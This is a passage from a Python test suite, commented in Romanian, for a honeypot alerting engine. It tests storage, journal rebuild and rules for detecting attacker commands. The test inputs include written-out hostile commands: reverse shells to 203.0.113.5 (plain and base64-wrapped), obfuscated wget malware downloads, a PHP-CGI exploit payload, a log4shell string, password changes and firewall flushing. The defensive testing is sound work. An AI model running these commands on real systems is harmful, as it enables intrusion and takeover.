    assert [a["rule"] for a in fifth["new_alerts"]] == ["brute_force"]

    # 2. daca salvarea pica, nu se schimba nimic in RAM; agentul retrimite si totul se face o data
    broken = Engine(BrokenStorage())
    try:
        broken.ingest(attack)
        assert False, "trebuia sa arunce OSError"
    except OSError:
        pass
    assert broken.stats_dict()["total_events"] == 0 and broken.tracker.failures == {}

    # 5. corelarea si clustering-ul nu mai compara toate perechile, dar gasesc aceleasi grupuri
    summaries = random_summaries(1, 300)
    found = gather_indicators(summaries)

    def linked(a, b):
        x, y = found[a], found[b]
        return bool((x["read"] & y["used"]) or (y["read"] & x["used"]) or (x["used"] & y["used"])
                    or (x["servers"] & y["servers"]) or (x["malware"] & y["malware"])
                    or (x["scripts"] & y["scripts"])
                    or (len(x["passwords"]) >= 3 and len(y["passwords"]) >= 3
                        and jaccard(x["passwords"], y["passwords"]) >= 0.6))

    assert any(found[ip]["scripts"] for ip in found)   # testul chiar acopera "acelasi script"
    assert sorted(c["ips"] for c in correlate(summaries)) == groups_from_pairs(list(found), linked)
    check_dbscan(summaries)
    assert restarted.campaigns() is restarted.campaigns()   # si rezultatul sta in cache


def check_dbscan(summaries):
    """cluster() (pe semnaturi diferite, cu greutati) = DBSCAN facut de mana pe fiecare IP:
    aceleasi nuclee in aceleasi familii; fiecare margine e langa un nucleu din familia ei;
    zgomotul (fara nucleu in jur) nu e in nicio familie."""
    signatures = behavior_signature(summaries)
    ips = list(signatures)
    near = {a: [b for b in ips if jaccard(signatures[a], signatures[b]) >= 0.5] for a in ips}   # el inclus
    core = {ip for ip in ips if len(near[ip]) >= MIN_IPS}
    expected = groups_from_pairs(sorted(core), lambda a, b: b in near[a])
    expected += [[ip] for ip in sorted(core) if not any(ip in group for group in expected)]
    families = cluster(summaries)
    assert sorted(sorted(set(f["ips"]) & core) for f in families) == sorted(expected)
    placed = {ip for f in families for ip in f["ips"]}
    for family in families:
        for ip in set(family["ips"]) - core:
            assert any(other in core and other in family["ips"] for other in near[ip])
    for ip in ips:
        if ip not in core:
            assert (ip in placed) == any(other in core for other in near[ip])


# --- baza de date (SQLite) ------------------------------------------------

def count(storage, table):
    return storage.conn.execute(f"SELECT COUNT(*) FROM {table}").fetchone()[0]


def lines(path):
    with open(path, encoding="utf-8") as f:
        return [line for line in f if line.strip()]


def test_no_saving_on_an_almost_full_disk():
    now = datetime(2026, 11, 27, 9, 0, tzinfo=timezone.utc)
    logins = [failed_login("91.240.118.172", n, now + timedelta(seconds=n)) for n in range(4)]
    normal = storage_module.MIN_FREE_BYTES
    assert normal == 2 * 1024 ** 3
    with tempfile.TemporaryDirectory() as folder:
        journal = os.path.join(folder, "received_events.jsonl")
        rejected = os.path.join(folder, "rejected_events.jsonl")
        storage = SqliteStorage(os.path.join(folder, "honeypot.db"), journal, rejected)
        no_journal = SqliteStorage(os.path.join(folder, "rebuilt.db"), None, None)
        try:
            engine = Engine(storage, cache_seconds=0)
            assert engine.ingest(logins[:2])["accepted"] == 2

            storage_module.MIN_FREE_BYTES = 2 ** 62   # orice disc pare plin
            for batch in (logins[2:], [{"event_type": "stricat"}]):   # evenimente noi; doar respinse
                try:
                    engine.ingest(batch)
                    assert False, "trebuia sa arunce OSError"
                except OSError as error:
                    assert "disc aproape plin" in str(error)
            # nimic scris, nicaieri, si parolele nesalvate nu conteaza la brute force
            assert count(storage, "events") == 2 and len(lines(journal)) == 2 and not os.path.exists(rejected)
            assert len(engine.tracker.failures["91.240.118.172"]) == 2
            assert engine.ingest(logins[:2])["duplicates"] == 2      # le avem deja: agentul nu le mai retrimite
            assert engine.stats_dict()["total_events"] == 2          # citirile merg
            assert Engine(no_journal).ingest(logins)["accepted"] == 4   # rebuild_db.py nu e oprit

            storage_module.MIN_FREE_BYTES = normal   # s-a eliberat loc: lotul retrimis intra
            assert engine.ingest(logins[2:])["accepted"] == 2 and len(lines(journal)) == 4
        finally:
            storage_module.MIN_FREE_BYTES = normal
            storage.close()
            no_journal.close()


def test_sqlite_storage():
    now = datetime(2026, 11, 27, 9, 0, tzinfo=timezone.utc)
    attacker = "91.240.118.172"
    attack = [failed_login(attacker, n, now + timedelta(seconds=n)) for n in range(5)]
    tricky = full(event_type="command_exec", when=now, event_id="abc123", payload_details={
        "command": "echo '; DROP TABLE events; -- \u0000 ăîșț \U0001F600", "extracted_url": "http://x/a"})
    other_format = full(event_type="session_start", ip="5.6.7.8", timestamp="2026-11-27T11:00:00+02:00")

    with tempfile.TemporaryDirectory() as folder:
        db = os.path.join(folder, "honeypot.db")
        journal = os.path.join(folder, "received_events.jsonl")
        rejected = os.path.join(folder, "rejected_events.jsonl")
        storage = SqliteStorage(db, journal, rejected)
        try:
            # setarile din CLAUDE.md: WAL, fara fisiere temporare, asteapta cand baza e ocupata, chei straine
            settings = [storage.conn.execute(f"PRAGMA {name}").fetchone()[0]
                        for name in ("journal_mode", "temp_store", "busy_timeout", "foreign_keys")]
            assert settings == ["wal", 2, 5000, 1]

            # un lot: evenimentele + alertele in baza, evenimentele si in jurnal, respinsul doar in fisier
            engine = Engine(storage, cache_seconds=0)
            result = engine.ingest(attack + [tricky, other_format, {**tricky, "source_ip": None}])
            assert result["accepted"] == 7 and result["rejected"] == 1
            assert count(storage, "events") == 7 and len(lines(journal)) == 7 and len(lines(rejected)) == 1
            assert count(storage, "alerts") == result["alerts_generated"] == 3   # cont critic, brute force, wget

            # ce iese din baza e exact ce a intrat, in aceeasi ordine (cu tot cu ' -- NUL, diacritice, emoji)
            saved = [json.loads(data) for (data,) in storage.conn.execute("SELECT data FROM events ORDER BY rowid")]
            assert [e["event_id"] for e in saved] == [e["event_id"] for e in storage_order(attack, tricky, other_format)]
            assert saved[5]["payload_details"]["command"] == tricky["payload_details"]["command"]
            assert [a["rule"] for a in saved_alerts(storage)] == ["critical_user_login", "brute_force", "download_attempt"]

            # timestamp-ul din coloana e mereu UTC, ca la agent (altfel ORDER BY ar amesteca formatele)
            times = dict(storage.conn.execute("SELECT event_id, timestamp FROM events"))
            assert times[saved[6]["event_id"]] == "2026-11-27T09:00:00.000Z"
            assert times["abc123"] == "2026-11-27T09:00:00.000Z"

            # acelasi lot de la un engine nou (nimic in RAM): baza stie ce are deja, nimic nu se dubleaza
            assert Engine(storage).ingest(attack + [tricky])["duplicates"] == 6
            assert count(storage, "events") == 7 and count(storage, "alerts") == 3

            # totul sau nimic: daca o alerta nu se poate scrie, nici evenimentele lotului nu raman
            fresh = full(ip="9.9.9.9", when=now)
            fresh["event_id"] = "fresh1"
            for bad_alert in ({"alert_id": "x", "event_id": "fresh1", "timestamp": fresh["timestamp"],
                               "source_ip": "9.9.9.9", "rule": None, "score": 1, "severity": "LOW"},
                              {"alert_id": "y", "event_id": "nu-exista", "timestamp": fresh["timestamp"],
                               "source_ip": "9.9.9.9", "rule": "port_probe", "score": 1, "severity": "LOW"}):
                try:
                    storage.save([fresh], [bad_alert])
                    assert False, "trebuia sa arunce sqlite3.IntegrityError"
                except sqlite3.IntegrityError:
                    pass
                assert count(storage, "events") == 7 and count(storage, "alerts") == 3
            # ...dar jurnalul le are (scris primul): la refacerea bazei, event_id arunca dublurile
            assert len(lines(journal)) == 7 + 2
            before_stats = engine.stats_dict()
            before_alerts = [a["alert_id"] for a in engine.alerts()[1]]
        finally:
            storage.close()

        # repornire: alta conexiune la acelasi fisier -> engine-ul reface aceleasi statistici si alerte
        storage = SqliteStorage(db, journal, rejected)
        try:
            restarted = Engine(storage, cache_seconds=0)
            assert restarted.load() == {"events": 7, "alerts": 3}
            assert restarted.stats_dict() == before_stats and before_stats["total_events"] == 7
            assert [a["alert_id"] for a in restarted.alerts()[1]] == before_alerts and len(before_alerts) == 3
            assert restarted.ingest(attack)["duplicates"] == 5
        finally:
            storage.close()

        # o baza cu tabelele unei versiuni vechi nu se deschide (s-ar strica): se reface din jurnal
        old = os.path.join(folder, "old.db")
        conn = sqlite3.connect(old)
        conn.execute("CREATE TABLE events (event_id TEXT PRIMARY KEY)")
        conn.execute("PRAGMA user_version = 1")
        conn.commit()
        conn.close()
        try:
            SqliteStorage(old, None, None)
            assert False, "trebuia sa refuze baza veche"
        except RuntimeError as error:
            assert "rebuild_db.py" in str(error)

        # o baza v2 (alte indexuri, aceleasi date) se aduce la zi singura, fara rebuild_db.py
        v2 = os.path.join(folder, "v2.db")
        storage = SqliteStorage(v2, None, None)
        Engine(storage).ingest(attack)
        storage.conn.executescript("DROP INDEX alerts_by_rule; DROP INDEX alerts_by_ip;"
                                   " CREATE INDEX alerts_by_ip ON alerts (source_ip, internal);"
                                   " PRAGMA user_version = 2;")
        storage.close()
        storage = SqliteStorage(v2, None, None)
        try:
            assert storage.conn.execute("PRAGMA user_version").fetchone()[0] == SCHEMA_VERSION == 3
            columns = [row[2] for row in storage.conn.execute("PRAGMA index_info(alerts_by_ip)")]
            assert columns == ["source_ip", "internal", "score"]
            assert storage.conn.execute("PRAGMA index_info(alerts_by_rule)").fetchall()
            assert count(storage, "events") == 5 and count(storage, "alerts") == 2
            assert Engine(storage, cache_seconds=0).blocklist() == [(attacker, 33)]   # 8 + brute force 25
        finally:
            storage.close()


def random_events(seed, count):
    """Evenimente la intamplare, ca de la agent: sesiuni pe mai multe IP-uri (unul privat),
    amestecate intre ele cum vin in loturi, fiecare sesiune in ordinea ei."""
    rng = random.Random(seed)
    ips = ["45.155.205.233", "91.240.118.172", "103.145.13.98", "192.168.1.50", "218.92.0.214"]
    pending = []   # (sesiune, evenimentele ei, inca netrimise)
    for n in range(count // 6):
        ip, protocol = rng.choice(ips), rng.choice(["SSH", "TELNET", "HTTP", "FTP"])
        items = []
        for _ in range(rng.randint(1, 12)):
            kind = rng.random()
            if kind < 0.4:
                items.append({"credentials": {"username": rng.choice(["root", "admin", "2210417553"]),
                                              "password": rng.choice(["root", "1234", "x", "Rp4tHx92kQ"]),
                                              "success": rng.random() < 0.2}})
            elif kind < 0.75:
                url = rng.choice(["", "", "http://1.2.3.4/x"])
                items.append({"event_type": "command_exec", "payload_details": {"extracted_url": url, "command": rng.choice(
                    ["uname -a", "cd /tmp; wget http://1.2.3.4/x", "crontab -l", "cat /etc/hostapd.conf", "busybox ECCHI"])}})
            else:
                items.append({"event_type": "http_request",
                              "payload_details": {"http_path": rng.choice(["/", "/.env", "/wp-login.php", "/cgi-bin/;wget"])}})
        pending.append([(ip, protocol, f"s{n}"), items])
    start = datetime(2026, 11, 27, 9, 0, tzinfo=timezone.utc)
    # primul eveniment vine din reteaua privata: "first_seen" difera cu si fara INCLUDE_INTERNAL
    events = [full(event_type="session_start", ip="192.168.1.50", when=start, session_id="lab")]
    while pending:
        entry = rng.choice(pending)
        (ip, protocol, session), items = entry
        fields = items.pop(0)
        events.append(full(ip=ip, when=start + timedelta(seconds=len(events)),
                           **{"protocol": protocol, "session_id": session, **fields}))
        if not items:
            pending.remove(entry)
    return events


def simple_stats(events, alerts):
    """Statisticile numarate direct in Python (cum facea LiveStats inainte de baza de date)."""
    by_ip = Counter(a["source_ip"] for a in alerts)
    logins = Counter(f"{e['credentials']['username']}:{e['credentials']['password']}"
                     for e in events if e["event_type"] == "login_attempt")
    return {
        "total_events": len(events),
        "total_alerts": len(alerts),
        "unique_attacker_ips": len(by_ip),
        "first_seen": min(e["timestamp"] for e in events),
        "last_seen": max(e["timestamp"] for e in events),
        "events_by_type": dict(Counter(e["event_type"] for e in events)),
        "alerts_by_severity": dict(Counter(a["severity"] for a in alerts)),
        "alerts_by_protocol": dict(Counter((a.get("protocol") or "necunoscut").upper() for a in alerts)),
        "top_ips": [{"ip": ip, "count": n} for ip, n in by_ip.most_common(10)],
        "top_countries": [],   # fara GeoIP in teste
        "top_credentials": [{"credentials": pair, "count": n} for pair, n in logins.most_common(10)],
    }


def test_database_reads_match_a_simple_count():
    events = random_events(7, 600)
    storage = SqliteStorage(":memory:", None, None)
    engine = Engine(storage, include_internal=True, cache_seconds=0, recent_alerts=40, max_sessions=None)
    hidden = Engine(storage, include_internal=False, cache_seconds=0, max_sessions=None)   # aceeasi baza
    alerts = []
    rng = random.Random(3)
    sent = 0
    while sent < len(events):   # loturi de marimi diferite: fisele sesiunilor se fac pe bucati
        size = rng.randint(1, 60)
        alerts += engine.ingest(events[sent:sent + size])["new_alerts"]
        sent += size
    assert len(alerts) > 100 and any(is_internal(e) for e in events)

    for reader, shown in ((engine, lambda item: True), (hidden, lambda item: not is_internal(item))):
        shown_events = [e for e in events if shown(e)]
        shown_alerts = [a for a in alerts if shown(a)]
        assert reader.stats_dict() == simple_stats(shown_events, shown_alerts)

        # fisa fiecarei sesiuni, facuta pe bucati in baza = fisa din toate evenimentele deodata
        expected = [session_summary(sid, items) for sid, items in group_sessions(shown_events).items()]
        assert sorted(reader.summaries(), key=lambda s: s["session_id"]) == \
            sorted(expected, key=lambda s: s["session_id"])

        # ultimele alerte (cea mai veche prima), cu evenimentul lipit de ele
        total, recent = reader.alerts()
        assert total == len(shown_alerts)
        assert [a["alert_id"] for a in recent] == [a["alert_id"] for a in shown_alerts][-reader.recent_limit:]
        assert all(a["node_id"] == "gateway" and a["alert_reason"] for a in recent)

        # fisa unui atacator: toate sesiunile si alertele lui
        ip = "91.240.118.172"
        profile = reader.attacker(ip)
        assert profile["sessions"] == sum(1 for s in expected if s["source_ip"] == ip)
        assert profile["total_alerts"] == sum(1 for a in shown_alerts if a["source_ip"] == ip)
    assert hidden.attacker("192.168.1.50") is None   # IP privat ascuns: nu stim nimic despre el

    # cu limita (MAX_SESSIONS): cele mai NOI sesiuni, in ordinea in care au inceput
    newest = Engine(storage, cache_seconds=0, max_sessions=5).summaries()
    assert [s["session_id"] for s in newest] == list(group_sessions(events))[-5:]
    # acelasi eveniment de doua ori in acelasi lot: o singura data
    twice = full(ip="7.7.7.7", when=datetime(2026, 11, 28, tzinfo=timezone.utc))
    assert engine.ingest([twice, twice])["duplicates"] == 1 and count(storage, "events") == len(events) + 1
    # un lot nou se vede la urmatoarea citire (cache-ul stie ca s-au schimbat datele)
    assert engine.stats_dict()["total_events"] == len(events) + 1
    assert engine.summaries()[-1]["source_ip"] == "7.7.7.7"


def test_rebuild_from_journal():
    now = datetime(2026, 11, 27, 9, 0, tzinfo=timezone.utc)
    attack = [failed_login("91.240.118.172", n, now + timedelta(seconds=n)) for n in range(6)]
    wget = full(event_type="command_exec", when=now, payload_details={"command": "wget http://x/a",
                                                                      "extracted_url": "http://x/a"})
    late = full(ip="9.9.9.9", when=now + timedelta(minutes=1), event_id="late1",
                credentials={"username": "admin", "password": "admin", "success": True})

    with tempfile.TemporaryDirectory() as folder:
        db = os.path.join(folder, "honeypot.db")
        journal = os.path.join(folder, "received_events.jsonl")
        storage = SqliteStorage(db, journal, os.path.join(folder, "rejected.jsonl"))
        try:
            engine = Engine(storage)
            engine.ingest(attack[:3])
            engine.ingest(attack[3:] + [wget])
            try:   # un lot care pica: ajunge in jurnal, dar nu in baza...
                storage.save([validate_event(late)[0]], [{"alert_id": "x", "event_id": "late1", "timestamp": late["timestamp"],
                                                          "source_ip": "9.9.9.9", "rule": None, "score": 1, "severity": "LOW"}])
            except sqlite3.IntegrityError:
                pass
            engine.ingest([late])   # ...si agentul il retrimite: in jurnal de doua ori
            before_events = [r[0] for r in storage.conn.execute("SELECT event_id FROM events ORDER BY rowid")]
            before_alerts = storage.conn.execute("SELECT alert_id, event_id, rule, score FROM alerts ORDER BY rowid").fetchall()
        finally:
            storage.close()
        with open(journal, "a", encoding="utf-8") as f:
            f.write("{o linie stricata\n")

        with open(db + "-wal", "w") as f:   # ca dupa un crash: -wal are date, se muta cu baza
            f.write("x")
        old = rebuild_db.move_old(db)
        assert not os.path.exists(db) and os.path.exists(old)
        assert not os.path.exists(db + "-wal") and os.path.exists(old + "-wal")
        os.remove(old + "-wal")   # nu e un WAL adevarat; fara el, baza veche ramane valida
        journal_before = lines(journal)
        stats = rebuild_db.rebuild(journal, db)
        assert lines(journal) == journal_before   # jurnalul doar se citeste, nu se rescrie peste el insusi
        assert stats == {"lines_ok": 9, "broken_lines": 1, "accepted": 8, "duplicates": 1, "rejected": 0, "alerts": 4}

        storage = SqliteStorage(db, None, None)
        try:   # aceleasi evenimente si aceleasi alerte, in aceeasi ordine
            assert [r[0] for r in storage.conn.execute("SELECT event_id FROM events ORDER BY rowid")] == before_events
            assert storage.conn.execute("SELECT alert_id, event_id, rule, score FROM alerts ORDER BY rowid").fetchall() \
                == before_alerts
            assert [rule for _, _, rule, _ in before_alerts] == ["critical_user_login", "brute_force",
                                                                 "download_attempt", "login_success"]
        finally:
            storage.close()


# --- reguli noi (SANS ISC / DShield, 07.12.2026) --------------------------------

def rule_of(text):
    return check_event(command(text)).rule


def test_new_command_rules():
    # recunoasterea dinaintea unui miner: procesoare, model, placa NVIDIA
    for text in ("nproc", "cat /proc/cpuinfo | grep name | wc -l", "lscpu", "lspci | grep -i nvidia"):
        assert rule_of(text) == "hardware_discovery", text
    assert rule_of("uname -a; nproc") == "hardware_discovery"          # 8 > 6
    # minerii concurenti
    assert rule_of("ps | grep '[Mm]iner'") == "competitor_check"
    assert check_event(command("ps | grep '[Mm]iner'")).details == {"match": "[mm]iner"}
    assert rule_of("pkill -9 -f xmrig") == "competitor_check"
    assert rule_of("/usr/bin/pkill kinsing") == "competitor_check"
    assert score(command("ps aux")) == 0
    assert score(command("echo miner")) == 0                            # numele singur nu ajunge
    # sesiunea Telegram si modemurile GSM / SMS
    assert rule_of("ls -la ~/.local/share/TelegramDesktop/tdata") == "credential_harvest"
    assert rule_of("find / -name tdata") == "credential_harvest"
    assert rule_of("curl http://169.254.169.254/computeMetadata/v1/") == "download_command"   # "metadata"
    assert rule_of("ls /dev/ttyGSM*") == "sms_harvest"
    assert rule_of("cat /etc/smsd.conf; ls /var/spool/sms/*") == "sms_harvest"
    # schimbarea parolei: doar ca nume de comanda
    for text in ('echo "root:Xk29aLq0" | chpasswd', 'echo -e "abc\\nabc" | passwd', "passwd root",
                 "sudo passwd", "/usr/bin/passwd", "busybox passwd", "LANG=C passwd", "(echo a; echo a) | passwd"):
        assert rule_of(text) == "password_change", text
    assert rule_of("cat /etc/passwd") == "read_passwd"
    assert rule_of("cat /etc/passwd | grep root") == "read_passwd"
    assert command_names("echo root:x | /usr/sbin/chpasswd; cat /etc/passwd") == ["echo", "chpasswd", "cat"]
    # atacul de 22 de secunde: chattr, hosts.deny
    assert rule_of("chattr -ia .ssh; lsattr") == "attribute_change"
    assert rule_of("chattr -ia .ssh; echo k >> .ssh/authorized_keys") == "ssh_key_persistence"   # 45 > 30
    assert rule_of("echo > /etc/hosts.deny") == "firewall_tamper"
    assert rule_of("iptables -F") == "firewall_tamper"
    assert severity(command("echo > /etc/hosts.deny")) == "HIGH"
    # vierme SSH
    assert rule_of("sshpass -p 123456 ssh -o StrictHostKeyChecking=no root@203.0.113.9") == "lateral_movement"
    # verifica daca e intr-un honeypot
    assert rule_of("ls /home/cowrie") == "honeypot_check"


def test_hidden_commands_are_revealed():
    for text in ('w"g"et http://203.0.113.5/x', "w'g'et http://x/y", "w\\get http://x/y",
                 "cd /tmp;${IFS}wget${IFS}http://x/y", "$'\\x77\\x67\\x65\\x74' http://x/y", "w$@get http://x/y",
                 "cd${IFS%??}/tmp;wget${IFS}http://x/y"):
        verdict = check_event(command(text))
        assert verdict.rule == "download_command" and verdict.details.get("decoded"), text
    assert unobfuscate("$'\\167\\147\\145\\164'") == "wget"                 # octal, ca printf
    # o comanda normala nu ascunde nimic
    assert reveal("cd /tmp; ls -la") == [] and reveal("uname -a") == []
    assert score(command('echo "hello" > /tmp/x')) == 0
    # sonda Mirai ramane sonda Mirai (si dupa decodare nu e nimic mai grav)
    assert check_event(command("echo -e '\\x6b\\x61\\x6d\\x69'")).rule == "shell_probe"

    # reverse shell ascuns in base64
    payload = base64.b64encode(b"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1").decode()
    hidden = command(f"echo {payload} | base64 -d | bash")
    assert check_event(hidden).rule == "reverse_shell" and severity(hidden) == "CRITICAL"
    assert check_event(hidden).details["decoded"] is True
    view = alert_view(build_alert(hidden, check_event(hidden)), hidden)
    assert "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1" in view["decoded_command"]
    # serverul de malware ascuns in base64: alerta de descarcare cu adresa lui, si in fisa sesiunii
    payload = base64.b64encode(b"cd /tmp; wget http://198.51.100.7/bins/x.arm7; chmod +x x.arm7").decode()
    hidden = command(f"echo {payload}|base64 --decode|sh")
    assert check_event(hidden).details == {"url": "http://198.51.100.7/bins/x.arm7", "decoded": True}
    assert reason(hidden) == "incercare de descarcare: http://198.51.100.7/bins/x.arm7"
    events = [login("root", "root", True, 0), {**hidden, "session_id": "s1", "timestamp": "2026-11-17T10:00:01.000Z"}]
    summary = session_summary("s1", events)
    assert summary["downloads"] == ["http://198.51.100.7/bins/x.arm7"] and "download" in summary["stages"]
    # base64 in base64
    inner = base64.b64encode(b"nc -e /bin/sh 203.0.113.5 4444").decode()
    outer = base64.b64encode(f"echo {inner} | base64 -d | sh".encode()).decode()
    assert check_event(command(f"echo {outer} | base64 -d | sh")).rule == "reverse_shell"
    # o cheie SSH sau binar in base64 nu se "decodeaza" in text
    assert reveal("echo AAAAB3NzaC1yc2EAAAADAQABAAABAQC7 | base64 -d") == []


def test_attacker_text_cannot_slow_us():
    # textul vine de la atacator: niciun regex nu are voie sa devina patratic (100 KB -> minute)
    nasty = ["grep " * 20000, "${IFS" * 20000, "a" * 100000 + " passwd", "x:" * 50000 + " passwd",
             "echo " + "QUFB" * 25000 + " | base64 -d", '"' * 100000, "\\x" * 50000, "a" * 99999 + "1",
             "a=" + "x" * 200 + ";" + "$a" * 50000, "a=b " * 25000, "a=" * 50000, "${a" * 30000]
    began = datetime.now()
    for text in nasty:
        check_event(command(text))
        normalize(text)
        session_summary("s", [login("root", "root", True, 0), {**command(text), "session_id": "s"}])
    assert (datetime.now() - began).total_seconds() < 5


def test_php_cgi_exploit_and_tool_tags():
    path = "/hello.world?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input"
    redtail = http(path, ua="libredtail-http", body="<?php shell_exec('wget http://203.0.113.5/x'); ?>")
    assert check_event(redtail).rule == "web_php_cgi" and severity(redtail) == "CRITICAL"
    view = alert_view(build_alert(redtail, check_event(redtail)), redtail)
    assert view["tags"] == ["redtail"] and view["technique"] == "T1190"
    assert view["alert_reason"] == f"exploit PHP-CGI (CVE-2024-4577) (allow_url_include) pe ruta: {path}"
    for agent, tag in (("Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "nmap"),
                       ("Go-http-client/1.1", "go_http"), ("python-requests/2.31.0", "python_requests"),
                       ("Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", "censys")):
        assert event_tags(http("/", ua=agent)) == [tag], agent
    assert event_tags(http("/", ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64)")) == []
    assert event_tags(command("cd /tmp; ./redtail.arm7 ssh")) == ["redtail"]


def test_honeypot_probe_logins():
    tracker = BruteForceTracker()
    probe = login("honeypot", "indexer", False, 0)
    assert check_event(probe, tracker).rule == "honeypot_login"
    assert reason(probe) == "login de test pentru honeypot (honeypot): honeypot:indexer"
    assert check_event(login("admin", "definitely_not_valid_creds", False, 1), tracker).rule == "honeypot_login"
    # acceptat de capcana: ramane login reusit (mai grav)
    assert check_event(login("admin", "definitely_not_valid_creds", True, 2)).rule == "login_success"
    assert len(tracker.failures["1.2.3.4"]) == 2                     # se numara si la brute force
    assert technique_for("honeypot_login")[0] == "T1497.001"
    assert score(login("admin", "admin123", False, 3), BruteForceTracker()) == 8   # login normal: ca inainte


def test_known_bots_are_tagged():
    events = [login("345gs5662d34", "345gs5662d34", False, 0), login("nproc", "nproc", False, 1)]
    summary = session_summary("s1", events)
    assert summary["tags"] == ["bot_345gs5662d34", "command_as_username"]
    assert present_stages(summary)["tag_labels"][0] == "botnetul 345gs5662d34"
    assert event_tags(login("root", "x", False, 0)) == []
    assert event_tags(login("uname -a", "x", False, 0)) == ["command_as_username"]
    # o eticheta, nu o alerta: fara brute force, un user obisnuit nu da alerta
    assert score(login("345gs5662d34", "345gs5662d34", False, 0), BruteForceTracker()) == 0


def test_tarpit_payload_is_checked():
    def knock(payload=None):
        return full(event_type="port_scan", protocol="TCP_RAW", target_port=7547, payload_details=payload)
    assert check_event(knock()).rule == "port_probe"
    tr069 = knock({"raw_data": "POST /UD/act?1 HTTP/1.1\\r\\n\\r\\n<NewNTPServer1>`cd /tmp;wget http://203.0.113.5/t`"
                               "</NewNTPServer1>", "extracted_url": "http://203.0.113.5/t"})
    assert check_event(tr069).rule == "download_attempt" and severity(tr069) == "HIGH"   # inainte: port_probe, 2p
    assert check_event(knock({"raw_data": "GET /?x=${jndi:ldap://x/a} HTTP/1.1"})).rule == "web_log4shell"
    assert check_event(knock({"raw_data": "\\x16\\x03\\x01\\x02\\x00\\x01"})).rule == "port_probe"   # TLS


def test_distributed_brute_force():
    start = datetime(2026, 12, 7, 10, 0, tzinfo=timezone.utc)

    def attempt(ip, n, user="ubuntu", when=None):
        return full(ip=ip, when=when or start + timedelta(seconds=n),
                    credentials={"username": user, "password": f"p{n}", "success": False})

    # IP-uri diferite, cate 2 parole fiecare, pe acelasi cont: alerta la al SPRAY_IPS-lea, o singura data
    tracker = BruteForceTracker()
    rules = []
    for n in range(SPRAY_IPS + 5):
        for k in range(2):
            rules.append(check_event(attempt(f"203.0.113.{n}", 10 * n + k), tracker).rule)
    assert rules.count("distributed_brute_force") == 1
    assert rules.index("distributed_brute_force") == 2 * (SPRAY_IPS - 1)
    assert "brute_force" not in rules
    event = attempt("203.0.113.200", 1)
    text = describe("distributed_brute_force", {"count": 20, "quiet": 2, "minutes": 10}, event)
    assert text == "brute force distribuit pe contul ubuntu: 20 IP-uri, fiecare cu cel mult 2 parole gresite in 10 minute"

    # un IP zgomotos (brute force clasic) nu se numara printre cele "linistite"
    tracker = BruteForceTracker()
    for n in range(30):
        check_event(attempt("198.51.100.1", n), tracker)
    rules = [check_event(attempt(f"203.0.113.{n}", 100 + n), tracker).rule for n in range(SPRAY_IPS - 1)]
    assert "distributed_brute_force" not in rules
    # dupa 10 minute, IP-urile vechi nu mai conteaza
    later = start + timedelta(minutes=30)
    assert check_event(attempt("203.0.113.250", 0, when=later), tracker).rule is None
    assert check_event(attempt("203.0.113.251", 0, when=later), tracker).rule is None
    # un cont de pe lista critica: prima incercare ramane "login pe cont critic" pana la prag
    assert check_event(attempt("192.0.2.1", 0, user="root"), BruteForceTracker()).rule == "critical_user_login"

    # lot care nu se poate salva: si numaratoarea pe cont revine la cum era
    broken = Engine(BrokenStorage())
    try:
        broken.ingest([attempt(f"203.0.113.{n}", n) for n in range(3)])
        assert False, "trebuia sa arunce OSError"
    except OSError:
        pass
    assert broken.tracker.by_user == {} and broken.tracker.failures == {}
    assert broken.counters["save_errors"] == 1 and broken.counters["batches"] == 0


def test_session_speed_and_pace():
    start = datetime(2026, 12, 7, 10, 0, tzinfo=timezone.utc)

    def session(gaps, commands):
        events = [full(ip="203.0.113.9", when=start,
                       credentials={"username": "root", "password": "root", "success": True})]
        when = start
        for gap, text in zip(gaps, commands):
            when += timedelta(seconds=gap)
            events.append(full(event_type="command_exec", ip="203.0.113.9", when=when,
                               payload_details={"command": text}))
        return session_summary("s", events)

    worm = session([1, 0.5, 0.5], ["uname -a", "echo k >> ~/.ssh/authorized_keys", 'echo "root:Xk29aLq0"|chpasswd'])
    assert worm["seconds_to_persistence"] == 1.5 and "fast_persistence" in worm["tags"]
    assert worm["command_count"] == 3 and worm["pace_seconds"] == 0.5 and "human_like" not in worm["tags"]
    human = session([5, 12, 8, 20], ["ls", "cd /var/www", "ls -la", "cat config.php"])
    assert human["pace_seconds"] == 13.3 and "human_like" in human["tags"]
    assert human["seconds_to_persistence"] is None and "fast_persistence" not in human["tags"]
    slow_worm = session([60, 60], ["uname -a", "crontab /tmp/c"])   # persistenta dupa 2 minute: nu e "rapida"
    assert slow_worm["seconds_to_persistence"] == 120.0 and slow_worm["tags"] == []
    # numaratoarea trece de limita listei (50 de comenzi pastrate)
    many = session([0.1] * 80, ["id"] * 80)
    assert many["command_count"] == 80 and len(many["commands"]) == 50

    # fisa salvata de versiunea veche (fara campurile noi) primeste campurile la primul lot nou
    old = session([1], ["uname -a"])
    for key in ("command_count", "first_command_at", "last_command_at", "pace_seconds", "login_success_at",
                "persistence_at", "seconds_to_persistence", "script_hash", "tags"):
        del old[key]
    add_events(old, [full(event_type="command_exec", ip="203.0.113.9", when=start + timedelta(seconds=3),
                          payload_details={"command": "crontab /tmp/c"})])
    assert old["command_count"] == 1 and "persistence" in old["stages"] and old["tags"] == []


def test_script_fingerprint():
    a = ["cd /tmp", "wget http://198.51.100.7/x.sh", 'echo "root:Xk29aLq0" | chpasswd', "sh x.sh"]
    b = ["cd /tmp", "wget http://203.0.113.80/x.sh", 'echo "root:Pw8812zzq" | chpasswd', "sh x.sh"]
    c = ["cd /tmp", 'w"g"et http://203.0.113.80/x.sh', "echo root:abc | chpasswd", "sh x.sh"]
    assert script_hash(a) == script_hash(b) == script_hash(c)
    assert normalize('echo "root:Xk29aLq0" | chpasswd') == "echo <cred> | chpasswd"
    assert normalize("cd /tmp; wget http://1.2.3.4/x; ./x 5.6.7.8:23 345gs5662d34") == "cd /tmp; wget <url>; ./x <ip> <rnd>"
    assert script_hash(a) != script_hash(["cd /tmp", "wget http://x/y.sh", "sh y.sh"])
    assert script_hash(a[1:] + a[:1]) != script_hash(a)                 # alta ordine = alt script
    assert script_hash(["uname -a", "nproc"]) is None                    # prea scurt

    # corelare: 3 IP-uri cu acelasi script (servere si parole diferite) = o campanie
